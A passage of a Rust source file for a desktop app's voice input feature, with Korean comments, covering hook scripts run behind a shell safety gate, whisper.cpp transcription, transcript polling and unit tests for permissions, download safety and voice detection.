            "-otxt",
            "-of",
            output_arg.as_str(),
        ]);
        let out = crate::process_io::output_capped_tokio(
            &mut command,
            MAX_VOICE_COMMAND_OUTPUT_BYTES,
            MAX_VOICE_COMMAND_OUTPUT_BYTES,
            (whisper_timeout_ms > 0).then(|| Duration::from_millis(whisper_timeout_ms)),
        )
        .await
        .map_err(|e| {
            if e.kind() == std::io::ErrorKind::TimedOut {
                voice_error(
                    "WHISPER_TIMEOUT",
                    "Whisper 전사가 시간 제한을 초과했습니다.",
                )
            } else {
                voice_error("WHISPER_EXEC_FAILED", format!("whisper-cli 실행 실패: {e}"))
            }
        })?;
        if !out.status.success() {
            return Err(voice_error(
                "WHISPER_FAILED",
                String::from_utf8_lossy(&out.stderr).trim(),
            ));
        }
        String::from_utf8_lossy(&out.stdout).trim().to_string()
    };
    let text = read_voice_transcript_text(&output_txt)
        .unwrap_or(output)
        .trim()
        .to_string();
    let _ = std::fs::remove_file(&output_txt);
    if text.is_empty() {
        Err(voice_error(
            "EMPTY_TRANSCRIPT",
            "Whisper가 비어 있는 전사 결과를 반환했습니다.",
        ))
    } else {
        Ok(text)
    }
}

fn voice_hook_base_dir() -> PathBuf {
    platform::home_dir().join(".lum_whisper")
}

fn default_voice_hook_script_path(kind: &str) -> PathBuf {
    let ext = if cfg!(windows) { "cmd" } else { "sh" };
    voice_hook_base_dir().join(format!("{kind}.{ext}"))
}

/// 보이스 훅 스크립트가 `~/.lum_whisper` 바로 아래의 실제 파일인지 검증한다.
/// 심볼릭 링크로 디렉터리 밖 파일을 실행하는 경로를 차단한다.
fn validate_voice_hook_script_path_within(base: &Path, path: &Path) -> Result<PathBuf, String> {
    let canonical_base = std::fs::canonicalize(base)
        .map_err(|e| format!("보이스 훅 디렉터리 해석 실패: {} ({e})", base.display()))?;
    let canonical_target = std::fs::canonicalize(path)
        .map_err(|e| format!("보이스 훅 스크립트 해석 실패: {} ({e})", path.display()))?;
    if canonical_target.parent() != Some(canonical_base.as_path()) {
        return Err(format!(
            "보이스 훅 스크립트는 {} 바로 아래에 있어야 합니다: {}",
            canonical_base.display(),
            canonical_target.display()
        ));
    }
    let meta = std::fs::metadata(&canonical_target)
        .map_err(|e| format!("보이스 훅 스크립트 메타데이터 실패: {e}"))?;
    if !meta.is_file() {
        return Err(format!(
            "보이스 훅 스크립트가 파일이 아닙니다: {}",
            canonical_target.display()
        ));
    }
    Ok(canonical_target)
}

#[derive(Debug, Clone)]
enum VoiceHook {
    Shell(String),
    Script(PathBuf),
}

#[derive(Debug, Clone, Serialize)]
pub struct VoiceHookDiagnostics {
    recording: bool,
    transcript_path: String,
    transcript_exists: bool,
    transcript_modified_ms: Option<u64>,
    transcript_preview: Option<String>,
    start_hook_kind: String,
    start_hook_configured: bool,
    start_hook_target: String,
    start_hook_runnable: bool,
    start_hook_runtime_label: String,
    stop_hook_kind: String,
    stop_hook_configured: bool,
    stop_hook_target: String,
    stop_hook_runnable: bool,
    stop_hook_runtime_label: String,
}

#[derive(Debug, Clone, Serialize)]
pub struct VoiceHookTemplateCreateResult {
    created: Vec<String>,
    skipped: Vec<String>,
}

#[derive(Debug, Clone, Serialize)]
pub struct VoiceTranscriptClearResult {
    removed: bool,
    path: String,
}

const START_TEMPLATE_SH: &str = include_str!("../../scripts/voice-hooks/start.example.sh");
const STOP_TEMPLATE_SH: &str = include_str!("../../scripts/voice-hooks/stop.example.sh");
const START_TEMPLATE_CMD: &str = include_str!("../../scripts/voice-hooks/start.example.cmd");
const STOP_TEMPLATE_CMD: &str = include_str!("../../scripts/voice-hooks/stop.example.cmd");

fn resolve_voice_hook(env_key: &str, kind: &str) -> Option<VoiceHook> {
    if let Ok(cmd) = std::env::var(env_key) {
        let trimmed = cmd.trim();
        if !trimmed.is_empty() {
            return Some(VoiceHook::Shell(trimmed.to_string()));
        }
    }
    let script = default_voice_hook_script_path(kind);
    if script.is_file()
        && validate_voice_hook_script_path_within(&voice_hook_base_dir(), &script).is_ok()
    {
        Some(VoiceHook::Script(script))
    } else {
        None
    }
}

fn voice_hook_descriptor(env_key: &str, kind: &str) -> (String, bool, String) {
    match resolve_voice_hook(env_key, kind) {
        Some(VoiceHook::Shell(cmd)) => ("env".into(), true, cmd),
        Some(VoiceHook::Script(path)) => ("script".into(), true, path.display().to_string()),
        None => (
            "missing".into(),
            false,
            default_voice_hook_script_path(kind).display().to_string(),
        ),
    }
}

fn voice_hook_runtime_status(env_key: &str, kind: &str) -> (bool, String) {
    match resolve_voice_hook(env_key, kind) {
        Some(VoiceHook::Shell(_)) => (true, "env 명령".into()),
        Some(VoiceHook::Script(_path)) => {
            if cfg!(windows) {
                (true, "파일 준비됨".into())
            } else {
                #[cfg(unix)]
                {
                    use std::os::unix::fs::PermissionsExt;
                    let runnable = std::fs::metadata(&_path)
                        .ok()
                        .map(|meta| meta.permissions().mode() & 0o111 != 0)
                        .unwrap_or(false);
                    (
                        runnable,
                        if runnable {
                            "실행 가능".into()
                        } else {
                            "실행 권한 없음".into()
                        },
                    )
                }
                #[cfg(not(unix))]
                {
                    (true, "파일 준비됨".into())
                }
            }
        }
        None => (false, "파일 없음".into()),
    }
}

fn voice_hook_template(kind: &str) -> &'static str {
    match (cfg!(windows), kind) {
        (true, "start") => START_TEMPLATE_CMD,
        (true, "stop") => STOP_TEMPLATE_CMD,
        (false, "start") => START_TEMPLATE_SH,
        (false, "stop") => STOP_TEMPLATE_SH,
        _ => "",
    }
}

/// 전사 파일을 읽고, 유효한 텍스트면 반환 후 파일 삭제.
/// 빈 텍스트면 None(파일 유지 — 외부 STT의 지연 쓰기 허용).
#[allow(clippy::collapsible_else_if)]
fn read_transcript_file(path: &Path, min_modified_ms: u64) -> Option<String> {
    let text = read_voice_transcript_text(path).map(|raw| raw.trim().to_string())?;

    let is_fresh = if min_modified_ms == 0 {
        true
    } else {
        if let Ok(meta) = std::fs::metadata(path) {
            if let Ok(modified) = meta.modified() {
                if let Ok(modified_ms) = modified
                    .duration_since(std::time::UNIX_EPOCH)
                    .map(|d| d.as_millis() as u64)
                {
                    let min_modified_ms =
                        min_modified_ms.saturating_sub(TRANSCRIPT_STALE_TOLERANCE_MS);
                    modified_ms >= min_modified_ms
                } else {
                    true
                }
            } else {
                true
            }
        } else {
            true
        }
    };

    if !is_fresh {
        let _ = std::fs::remove_file(path);
        None
    } else if text.is_empty() {
        // 빈 파일은 즉시 삭제하지 않는다.
        // 일부 STT 파이프라인은 파일을 먼저 만들고 나중에 내용을 채운다.
        None
    } else {
        let _ = std::fs::remove_file(path);
        Some(text)
    }
}

/// 전사 파일을 읽되 삭제하지 않는다.
/// 외부 STT가 중간 결과를 같은 파일에 갱신하는 경우 live preview에 사용한다.
#[allow(clippy::collapsible_else_if)]
fn read_partial_transcript_file(path: &Path, min_modified_ms: u64) -> Option<String> {
    let text = read_voice_transcript_text(path).map(|raw| raw.trim().to_string())?;

    let is_fresh = if min_modified_ms == 0 {
        true
    } else {
        if let Ok(meta) = std::fs::metadata(path) {
            if let Ok(modified) = meta.modified() {
                if let Ok(modified_ms) = modified
                    .duration_since(std::time::UNIX_EPOCH)
                    .map(|d| d.as_millis() as u64)
                {
                    let min_modified_ms =
                        min_modified_ms.saturating_sub(TRANSCRIPT_STALE_TOLERANCE_MS);
                    modified_ms >= min_modified_ms
                } else {
                    true
                }
            } else {
                true
            }
        } else {
            true
        }
    };

    if !is_fresh || text.is_empty() {
        return None;
    }

    Some(text)
}

/// 전사 파일이 외부 프로세스에서 늦게 생성될 수 있어 짧게 폴링 대기.
async fn wait_transcript_file(path: &Path, min_modified_ms: u64, wait_ms: u64) -> Option<String> {
    if let Some(text) = read_transcript_file(path, min_modified_ms) {
        return Some(text);
    }
    if wait_ms == 0 {
        return None;
    }

    let deadline = std::time::Instant::now() + Duration::from_millis(wait_ms);
    let poll = Duration::from_millis(100);
    loop {
        tokio::time::sleep(poll).await;
        if let Some(text) = read_transcript_file(path, min_modified_ms) {
            return Some(text);
        }
        if std::time::Instant::now() >= deadline {
            return None;
        }
    }
}

fn spawn_partial_transcript_watcher(app: tauri::AppHandle, session_id: u64, min_modified_ms: u64) {
    tauri::async_runtime::spawn(async move {
        let path = transcript_file_path();
        let poll = Duration::from_millis(250);
        let mut last_emitted = String::new();

        loop {
            tokio::time::sleep(poll).await;

            let snapshot = match voice_state_snapshot() {
                Ok(snapshot) => snapshot,
                Err(_) => break,
            };

            if snapshot.session_id != session_id {
                break;
            }
            if !snapshot.recording && !snapshot.stopping {
                break;
            }

            if let Some(text) = read_partial_transcript_file(&path, min_modified_ms) {
                if text != last_emitted {
                    last_emitted = text.clone();
                    let _ = app.emit("voice_transcript_partial", text);
                }
            }
        }
    });
}

async fn run_shell_capture(cmd: &str, timeout_ms: u64) -> Result<String, String> {
    let report = crate::sandbox::verify_command_safety(cmd.to_string());
    if matches!(
        report.level,
        crate::sandbox::SecurityLevel::Blocked | crate::sandbox::SecurityLevel::Dangerous
    ) {
        return Err(voice_error(
            "COMMAND_BLOCKED",
            format!(
                "셸 명령이 안전 게이트에서 차단되었습니다: {}",
                report.reason
            ),
        ));
    }
    let mut command = if cfg!(windows) {
        let mut c = TokioCommand::new("cmd");
        c.args(["/C", cmd]);
        c
    } else {
        let mut c = TokioCommand::new("sh");
        c.args(["-c", cmd]);
        c
    };

    let out = crate::process_io::output_capped_tokio(
        &mut command,
        MAX_VOICE_COMMAND_OUTPUT_BYTES,
        MAX_VOICE_COMMAND_OUTPUT_BYTES,
        (timeout_ms > 0).then(|| Duration::from_millis(timeout_ms)),
    )
    .await
    .map_err(|e| {
        if e.kind() == std::io::ErrorKind::TimedOut {
            voice_error(
                "COMMAND_TIMEOUT",
                format!("명령 실행이 시간 제한을 초과했습니다 ({timeout_ms}ms): {cmd}"),
            )
        } else {
            voice_error("COMMAND_EXEC_FAILED", format!("명령 실행 실패: {e}"))
        }
    })?;
    if !out.status.success() {
        let stderr = String::from_utf8_lossy(&out.stderr).trim().to_string();
        return Err(if stderr.is_empty() {
            voice_error(
                "COMMAND_EXIT_NON_ZERO",
                format!("명령이 비정상 종료되었습니다: {cmd}"),
            )
        } else {
            voice_error("COMMAND_STDERR", format!("명령 실행 오류: {stderr}"))
        });
    }
    Ok(String::from_utf8_lossy(&out.stdout).trim().to_string())
}

async fn run_script_capture(path: &Path, timeout_ms: u64) -> Result<String, String> {
    validate_voice_hook_script_path_within(&voice_hook_base_dir(), path)
        .map_err(|e| voice_error("HOOK_SCRIPT_BLOCKED", e))?;
    let mut command = if cfg!(windows) {
        let mut c = TokioCommand::new("cmd");
        c.arg("/C").arg(path);
        c
    } else {
        let mut c = TokioCommand::new("sh");
        c.arg(path);
        c
    };

    let out = crate::process_io::output_capped_tokio(
        &mut command,
        MAX_VOICE_COMMAND_OUTPUT_BYTES,
        MAX_VOICE_COMMAND_OUTPUT_BYTES,
        (timeout_ms > 0).then(|| Duration::from_millis(timeout_ms)),
    )
    .await
    .map_err(|e| {
        if e.kind() == std::io::ErrorKind::TimedOut {
            voice_error(
                "COMMAND_TIMEOUT",
                format!(
                    "스크립트 실행이 시간 제한을 초과했습니다 ({timeout_ms}ms): {}",
                    path.display()
                ),
            )
        } else {
            voice_error("COMMAND_EXEC_FAILED", format!("스크립트 실행 실패: {e}"))
        }
    })?;
    if !out.status.success() {
        let stderr = String::from_utf8_lossy(&out.stderr).trim().to_string();
        return Err(if stderr.is_empty() {
            voice_error(
                "COMMAND_EXIT_NON_ZERO",
                format!("스크립트가 비정상 종료되었습니다: {}", path.display()),
            )
        } else {
            voice_error("COMMAND_STDERR", format!("스크립트 실행 오류: {stderr}"))
        });
    }
    Ok(String::from_utf8_lossy(&out.stdout).trim().to_string())
}

async fn run_voice_hook_capture(hook: &VoiceHook, timeout_ms: u64) -> Result<String, String> {
    match hook {
        VoiceHook::Shell(cmd) => {
            // env 기반 훅 명령도 ReAct 셸과 동일한 안전 게이트를 통과해야 실행한다.
            let report = crate::sandbox::verify_command_safety(cmd.clone());
            if matches!(
                report.level,
                crate::sandbox::SecurityLevel::Blocked | crate::sandbox::SecurityLevel::Dangerous
            ) {
                return Err(voice_error(
                    "HOOK_COMMAND_BLOCKED",
                    format!(
                        "보이스 훅 명령이 안전 게이트에서 차단되었습니다: {}",
                        report.reason
                    ),
                ));
            }
            run_shell_capture(cmd, timeout_ms).await
        }
        VoiceHook::Script(path) => run_script_capture(path, timeout_ms).await,
    }
}

/// 음성 입력 시작.
/// 외부 시작 훅이 있으면 기존 훅 오케스트레이션을 사용하고,
/// 없으면 기본 마이크를 CPAL로 캡처한다.
/// - `LUM_VOICE_START_CMD`가 있으면 실행 (예: 외부 녹음 프로세스 시작)
/// - 미설정 시 `~/.lum_whisper/start.(sh|cmd)`가 있으면 자동 실행
/// - 둘 다 없으면 앱 내 캡처 후 `whisper.cpp`로 전사한다.
async fn start_voice_recording_with_app(app: Option<tauri::AppHandle>) -> Result<(), String> {
    let started_ms = mark_recording_started()?;
    let session_id = voice_state_snapshot()?.session_id;

    // 이전 세션의 잔여 전사 파일을 남기면 잘못된 텍스트가 재사용될 수 있어 정리.
    let _ = std::fs::remove_file(transcript_file_path());

    if let Some(hook) = resolve_voice_hook("LUM_VOICE_START_CMD", "start") {
        let timeout_ms = parse_voice_timeout_ms(
            "LUM_VOICE_START_CMD_TIMEOUT_MS",
            DEFAULT_VOICE_START_CMD_TIMEOUT_MS,
        );
        if let Err(e) = run_voice_hook_capture(&hook, timeout_ms).await {
            // 외부 훅 실패면 녹음 상태 롤백.
            set_voice_state(false, 0)?;
            return Err(voice_error(
                "START_HOOK_FAILED",
                format!("음성 시작 훅 실패: {e}"),
            ));
        }
    } else {
        if let Err(e) = ensure_native_whisper_model(app.as_ref()).await {
            set_voice_state(false, 0)?;
            return Err(e);
        }
        if let Err(e) = start_native_voice_capture(app, session_id) {
            // 네이티브 마이크 권한 거부/장치 부재도 기존 상태 머신을 남기지 않는다.
            set_voice_state(false, 0)?;
            return Err(e);
        }
    }

    // started_ms는 실패 롤백/디버깅 추적용으로 내부에서만 사용.
    let _ = started_ms;

    Ok(())
}

#[cfg(test)]
async fn start_voice_recording_inner() -> Result<(), String> {
    start_voice_recording_with_app(None).await
}

#[tauri::command]
pub async fn start_voice_recording(app: tauri::AppHandle) -> Result<(), String> {
    match start_voice_recording_with_app(Some(app.clone())).await {
        Ok(()) => {
            let _ = app.emit("voice_recording_state", true);
            if let Ok(state) = voice_state_snapshot() {
                if state.recording {
                    spawn_partial_transcript_watcher(
                        app.clone(),
                        state.session_id,
                        state.started_ms,
                    );
                }
            }
            Ok(())
        }
        Err(e) => {
            // 이미 녹음 중인 경우 등에도 프론트 상태를 정확히 동기화한다.
            if let Ok(on) = voice_recording_status() {
                let _ = app.emit("voice_recording_state", on);
            }
            Err(e)
        }
    }
}

/// 현재 녹음 진행 상태 조회.
#[tauri::command]
pub fn voice_recording_status() -> Result<bool, String> {
    let state = voice_state_lock()
        .lock()
        .map_err(|_| voice_error("STATE_LOCK_POISONED", "voice state lock poisoned"))?;
    // stop 전환 중(stopping=true)에도 프론트는 녹음 active로 취급해야
    // 마이크 버튼이 중간 상태에서 깜빡이며 잘못된 재시도를 유도하지 않는다.
    Ok(state.recording || state.stopping)
}

#[tauri::command]
pub fn voice_hook_diagnostics() -> Result<VoiceHookDiagnostics, String> {
    let transcript_path = transcript_file_path();
    let transcript_exists = transcript_path.is_file();
    let transcript_modified_ms = std::fs::metadata(&transcript_path)
        .ok()
        .and_then(|meta| meta.modified().ok())
        .and_then(|modified| modified.duration_since(std::time::UNIX_EPOCH).ok())
        .map(|duration| duration.as_millis() as u64);
    let transcript_preview = read_voice_transcript_text(&transcript_path)
        .map(|raw| raw.split_whitespace().collect::<Vec<_>>().join(" "))
        .map(|trimmed| trimmed.trim().to_string())
        .filter(|text| !text.is_empty());
    let recording = voice_recording_status()?;
    let (start_hook_kind, start_hook_configured, start_hook_target) =
        voice_hook_descriptor("LUM_VOICE_START_CMD", "start");
    let (start_hook_runnable, start_hook_runtime_label) =
        voice_hook_runtime_status("LUM_VOICE_START_CMD", "start");
    let (stop_hook_kind, stop_hook_configured, stop_hook_target) =
        voice_hook_descriptor("LUM_VOICE_STOP_CMD", "stop");
    let (stop_hook_runnable, stop_hook_runtime_label) =
        voice_hook_runtime_status("LUM_VOICE_STOP_CMD", "stop");

    Ok(VoiceHookDiagnostics {
        recording,
        transcript_path: transcript_path.display().to_string(),
        transcript_exists,
        transcript_modified_ms,
        transcript_preview,
        start_hook_kind,
        start_hook_configured,
        start_hook_target,
        start_hook_runnable,
        start_hook_runtime_label,
        stop_hook_kind,
        stop_hook_configured,
        stop_hook_target,
        stop_hook_runnable,
        stop_hook_runtime_label,
    })
}

#[tauri::command]
pub fn create_default_voice_hook_files() -> Result<VoiceHookTemplateCreateResult, String> {
    let mut created = Vec::new();
    let mut skipped = Vec::new();

    for kind in ["start", "stop"] {
        let path = default_voice_hook_script_path(kind);
        if path.exists() {
            skipped.push(path.display().to_string());
            continue;
        }
        if let Some(parent) = path.parent() {
            crate::fs_atomic::ensure_private_dir(parent).map_err(|e| {
                voice_error(
                    "HOOK_TEMPLATE_CREATE_FAILED",
                    format!("음성 훅 디렉터리 생성 실패: {e}"),
                )
            })?;
        }
        crate::fs_atomic::atomic_write_str(&path, voice_hook_template(kind)).map_err(|e| {
            voice_error(
                "HOOK_TEMPLATE_CREATE_FAILED",
                format!("음성 훅 템플릿 생성 실패: {e}"),
            )
        })?;
        created.push(path.display().to_string());
    }

    Ok(VoiceHookTemplateCreateResult { created, skipped })
}

#[tauri::command]
pub fn clear_voice_transcript_file() -> Result<VoiceTranscriptClearResult, String> {
    let path = transcript_file_path();
    let removed = if path.exists() {
        std::fs::remove_file(&path).map_err(|e| {
            voice_error(
                "TRANSCRIPT_CLEAR_FAILED",
                format!("transcript 파일 삭제 실패: {e}"),
            )
        })?;
        true
    } else {
        false
    };

    Ok(VoiceTranscriptClearResult {
        removed,
        path: path.display().to_string(),
    })
}

/// 음성 입력 중지 + 텍스트 반환.
/// 우선순위:
/// 1) `LUM_VOICE_STOP_CMD` stdout (외부 STT 파이프라인)
/// 2) `~/.lum_whisper/stop.(sh|cmd)` stdout
/// 3) `~/.lum_whisper/last_transcript.txt` 파일
///
/// 없으면 명확한 에러 반환.
async fn stop_voice_recording_inner() -> Result<String, String> {
    let started_ms = mark_recording_stopped()?;
    // 시작 훅이 없었던 경우에만 슬롯이 채워진다. stream을 여기서 drop해 캡처를 즉시 중단한다.
    if let Some(capture) = take_native_voice_capture()? {
        let wav = match write_native_wav(capture) {
            Ok(wav) => wav,
            Err(err) => {
                finish_stop(false, 0)?;
                return Err(err);
            }
        };
        let transcript = transcribe_native_wav(&wav).await;
        finish_stop(false, 0)?;
        return transcript;
    }

    if let Some(hook) = resolve_voice_hook("LUM_VOICE_STOP_CMD", "stop") {
        let out = run_voice_hook_capture(
            &hook,
            parse_voice_timeout_ms(
                "LUM_VOICE_STOP_CMD_TIMEOUT_MS",
                DEFAULT_VOICE_STOP_CMD_TIMEOUT_MS,
            ),
        )
        .await;
        match out {
            Ok(out) if !out.is_empty() => {
                finish_stop(false, 0)?;
                return Ok(out);
            }
            Ok(_) => {}
            Err(err) => {
                let path = transcript_file_path();
                if let Some(t) =
                    wait_transcript_file(&path, started_ms, voice_transcript_wait_ms()).await
                {
                    finish_stop(false, 0)?;
                    return Ok(t);
                }
                finish_stop(true, started_ms)?;
                return Err(err);
            }
        }
    }

    let path = transcript_file_path();
    if let Some(t) = wait_transcript_file(&path, started_ms, voice_transcript_wait_ms()).await {
        finish_stop(false, 0)?;
        return Ok(t);
    }

    finish_stop(false, 0)?;
    Err(voice_error(
        "TRANSCRIPT_NOT_FOUND",
        "음성 인식 결과를 찾지 못했습니다. LUM_VOICE_STOP_CMD, ~/.lum_whisper/stop.(sh|cmd) 또는 ~/.lum_whisper/last_transcript.txt를 설정하세요.",
    ))
}

/// 음성 입력 중지 + 텍스트 반환 + 전사 이벤트 emit.
#[tauri::command]
pub async fn stop_voice_recording(app: tauri::AppHandle) -> Result<String, String> {
    let result = stop_voice_recording_inner().await;
    // stop 훅 실패 시 rollback될 수 있어 실제 상태를 재조회해 emit.
    let recording_on = voice_recording_status().unwrap_or(false);
    let _ = app.emit("voice_recording_state", recording_on);
    if let Ok(text) = &result {
        let _ = app.emit("voice_transcript", text.clone());
    }
    result
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::sync::Mutex;

    // voice_state + 환경변수(LUM_VOICE_*)는 글로벌 — 병렬 시 race.
    // 모든 audio 테스트를 직렬화.
    static AUDIO_TEST_LOCK: tokio::sync::Mutex<()> = tokio::sync::Mutex::const_new(());

    fn reset_state() {
        if let Ok(mut s) = voice_state_lock().lock() {
            s.recording = false;
            s.started_ms = 0;
            s.stopping = false;
        }
        // 실제 마이크를 열었던 테스트가 다음 훅 기반 테스트에 영향을 주지 않게 정리.
        if let Ok(mut capture) = native_voice_capture_lock().lock() {
            *capture = None;
        }
    }

    fn with_temp_home(prefix: &str) -> (PathBuf, Option<String>) {
        let tmp_home = std::env::temp_dir().join(format!(
            "lum_voice_{}_{}_{}",
            prefix,
            std::process::id(),
            now_ms()
        ));
        std::fs::create_dir_all(&tmp_home).unwrap();
        let old_home = std::env::var("HOME").ok();
        std::env::set_var("HOME", &tmp_home);
        (tmp_home, old_home)
    }

    fn restore_home(old_home: Option<String>) {
        if let Some(home) = old_home {
            std::env::set_var("HOME", home);
        } else {
            std::env::remove_var("HOME");
        }
    }

    #[tokio::test]
    async fn native_capture_wav는_단일채널_16비트로_저장된다() {
        let _g = AUDIO_TEST_LOCK.lock().await;
        let (_tmp_home, old_home) = with_temp_home("native_wav");
        let capture = CapturedVoiceSamples {
            samples: vec![-1.0, 0.0, 1.0],
            truncated: false,
        };

        let path = write_native_wav(capture).expect("native wav should be written");
        let reader = hound::WavReader::open(&path).expect("written wav should be readable");
        assert_eq!(reader.spec().channels, 1);
        assert_eq!(reader.spec().sample_rate, 16_000);
        assert_eq!(reader.spec().bits_per_sample, 16);
        assert_eq!(reader.into_samples::<i16>().count(), 3);

        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            assert_eq!(
                std::fs::metadata(&path).unwrap().permissions().mode() & 0o777,
                0o600
            );
            let dir = path.parent().unwrap();
            assert_eq!(
                std::fs::metadata(dir).unwrap().permissions().mode() & 0o777,
                0o700
            );
        }
        let _ = std::fs::remove_file(path);
        restore_home(old_home);
    }

    #[tokio::test]
    async fn native_capture는_48khz를_16khz로_다운샘플한다() {
        let _g = AUDIO_TEST_LOCK.lock().await;
        let target = Arc::new(Mutex::new(NativeSampleBuffer {
            samples: Vec::with_capacity(160),
            phase: 0.0,
            truncated: false,
            speech_detected: false,
            silent_input_frames: 0,
            auto_stop: false,
        }));
        let input = vec![0.25_f32; 480]; // 48kHz에서 10ms = 16kHz에서 160 samples
        append_native_samples(&target, &input, 1, 48_000, 160, |v| v);
        let buffer = target.lock().unwrap();
        assert_eq!(buffer.samples.len(), 160);
        assert!(!buffer.truncated);
    }

    #[tokio::test]
    async fn native_vad는_발화후_800ms_무음에서만_자동종료한다() {
        let _g = AUDIO_TEST_LOCK.lock().await;
        std::env::remove_var("LUM_VOICE_VAD_SILENCE_MS");
        std::env::remove_var("LUM_VOICE_VAD_THRESHOLD");
        let mut buffer = NativeSampleBuffer {
            samples: Vec::new(),
            phase: 0.0,
            truncated: false,
            speech_detected: false,
            silent_input_frames: 0,
            auto_stop: false,
        };

        update_native_vad(&mut buffer, 0.0, 48_000, 48_000);
        assert!(!buffer.auto_stop, "발화 전 무음만으로는 종료하면 안 된다");
        update_native_vad(&mut buffer, 0.1, 1, 48_000);
        update_native_vad(&mut buffer, 0.0, 38_399, 48_000);
        assert!(!buffer.auto_stop);
        update_native_vad(&mut buffer, 0.0, 1, 48_000);
        assert!(buffer.auto_stop);
    }

    #[tokio::test]
    async fn native_vad는_임계값_이상_발화면_무음카운터를_초기화한다() {
        let _g = AUDIO_TEST_LOCK.lock().await;
        let mut buffer = NativeSampleBuffer {
            samples: Vec::new(),
            phase: 0.0,
            truncated: false,
            speech_detected: false,
            silent_input_frames: 0,
            auto_stop: false,
        };
        update_native_vad(&mut buffer, 0.1, 1, 48_000);
        update_native_vad(&mut buffer, 0.0, 10_000, 48_000);
        update_native_vad(&mut buffer, 0.1, 1, 48_000);
        assert_eq!(buffer.silent_input_frames, 0);
        assert!(!buffer.auto_stop);
    }

    #[tokio::test]
    async fn whisper_모델_lazy_download_기본값과_옵트아웃을_해석한다() {
        let _g = AUDIO_TEST_LOCK.lock().await;
        std::env::remove_var("LUM_WHISPER_MODEL_DOWNLOAD_URL");
        std::env::remove_var("LUM_WHISPER_AUTO_DOWNLOAD");
        assert_eq!(
            native_model_download_url(),
            DEFAULT_WHISPER_MODEL_DOWNLOAD_URL
        );
        assert!(native_model_auto_download_enabled());
        assert_eq!(
            native_model_expected_sha1(DEFAULT_WHISPER_MODEL_DOWNLOAD_URL),
            Some(DEFAULT_WHISPER_MODEL_SHA1)
        );

        std::env::set_var(
            "LUM_WHISPER_MODEL_DOWNLOAD_URL",
            "http://unsafe.example/model.bin",
        );
        std::env::set_var("LUM_WHISPER_AUTO_DOWNLOAD", "off");
        assert_eq!(
            native_model_download_url(),
            DEFAULT_WHISPER_MODEL_DOWNLOAD_URL
        );
        assert_eq!(
            native_model_expected_sha1("https://example.com/model.bin"),
            None
        );
        assert!(!native_model_auto_download_enabled());
        std::env::remove_var("LUM_WHISPER_MODEL_DOWNLOAD_URL");
        std::env::remove_var("LUM_WHISPER_AUTO_DOWNLOAD");
    }

    #[tokio::test]
    async fn whisper_모델_lazy_download_임시파일은_원본을_덮어쓰지_않는다() {
        let _g = AUDIO_TEST_LOCK.lock().await;
        let model = PathBuf::from("/tmp/ggml-base.bin");
        let temp = native_model_download_temp_path(&model);
        assert_ne!(temp, model);
        assert!(temp.to_string_lossy().contains("ggml-base.bin.part-"));
    }

    #[tokio::test]
    async fn voice_transcript_reader_는_상한_초과_파일을_거부한다() {
        let _g = AUDIO_TEST_LOCK.lock().await;
        let dir = std::env::temp_dir().join(format!(
            "lum_voice_transcript_cap_{}_{}",
            std::process::id(),
            now_ms()
        ));
        std::fs::create_dir_all(&dir).unwrap();
        let path = dir.join("transcript.txt");
        std::fs::write(&path, vec![b'a'; (MAX_VOICE_TRANSCRIPT_BYTES + 1) as usize]).unwrap();
        assert!(read_voice_transcript_text(&path).is_none());

        std::fs::write(&path, "ok").unwrap();
        assert_eq!(read_voice_transcript_text(&path).as_deref(), Some("ok"));
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[tokio::test]
    async fn whisper_모델_크기_상한은_경계에서_정확하다() {
        let limit = 1024;
        assert!(whisper_model_size_allowed(0, 0, limit));
        assert!(whisper_model_size_allowed(limit - 1, 1, limit));
        assert!(!whisper_model_size_allowed(limit, 1, limit));
        assert!(!whisper_model_size_allowed(u64::MAX, 1, limit));
    }

    #[tokio::test]
    async fn whisper_다운로드_클라이언트는_http_리다이렉트를_따르지_않는다() {
        use tokio::io::{AsyncReadExt, AsyncWriteExt};
        use tokio::net::TcpListener;

        let _g = AUDIO_TEST_LOCK.lock().await;
        let target = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let target_addr = target.local_addr().unwrap();
        let redirector = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let redirector_addr = redirector.local_addr().unwrap();
        let redirect_task = tokio::spawn(async move {
            if let Ok((mut socket, _)) = redirector.accept().await {
                let mut buf = [0u8; 1024];
                let _ = socket.read(&mut buf).await;
                let response = format!(
                    "HTTP/1.1 302 Found\r\nLocation: http://{target_addr}/evil.bin\r\nContent-Length: 0\r\nConnection: close\r\n\r\n"
                );
                let _ = socket.write_all(response.as_bytes()).await;
            }
        });

        let client = whisper_download_client().expect("client should build");
        let result = client
            .get(format!("http://{redirector_addr}/start"))
            .send()
            .await;
        assert!(result.is_err(), "http 리다이렉트는 거부되어야 함");

        let followed = tokio::time::timeout(Duration::from_millis(200), target.accept()).await;
        assert!(
            followed.is_err(),
            "리다이렉트 대상으로 요청이 추적되면 안 됨"
        );
        redirect_task.abort();
    }

    #[tokio::test]
    async fn native_whisper_기본경로는_lum_whisper_아래다() {
        let _g = AUDIO_TEST_LOCK.lock().await;
        let (_tmp_home, old_home) = with_temp_home("native_paths");
        assert!(default_whisper_cli_path().ends_with(if cfg!(windows) {
            "whisper-cli.exe"
        } else {
            "whisper-cli"
        }));
        assert!(default_whisper_model_path().ends_with("models/ggml-base.bin"));
        restore_home(old_home);
    }

    #[tokio::test]
    async fn whisper_언어는_한국어_기본값과_환경변수_재정의를_지원한다() {
        let _g = AUDIO_TEST_LOCK.lock().await;
        std::env::remove_var("LUM_WHISPER_LANGUAGE");
        assert_eq!(whisper_language(), "ko");

        std::env::set_var("LUM_WHISPER_LANGUAGE", " EN ");
        assert_eq!(whisper_language(), "en");
        std::env::set_var("LUM_WHISPER_LANGUAGE", "ko kr");
        assert_eq!(whisper_language(), "ko");
        std::env::remove_var("LUM_WHISPER_LANGUAGE");
    }

    #[tokio::test]
    async fn native_전사실패에도_녹음_wav는_삭제된다() {
        let _g = AUDIO_TEST_LOCK.lock().await;
        let (_tmp_home, old_home) = with_temp_home("native_cleanup");
        std::env::remove_var("LUM_WHISPER_MODEL");
        std::env::remove_var("LUM_WHISPER_CPP_CMD");
        let capture = CapturedVoiceSamples {
            samples: vec![0.1, -0.1],
            truncated: false,
        };
        let wav = write_native_wav(capture).expect("native wav should be written");
        let result = transcribe_native_wav(&wav).await;
        assert!(result
            .unwrap_err()
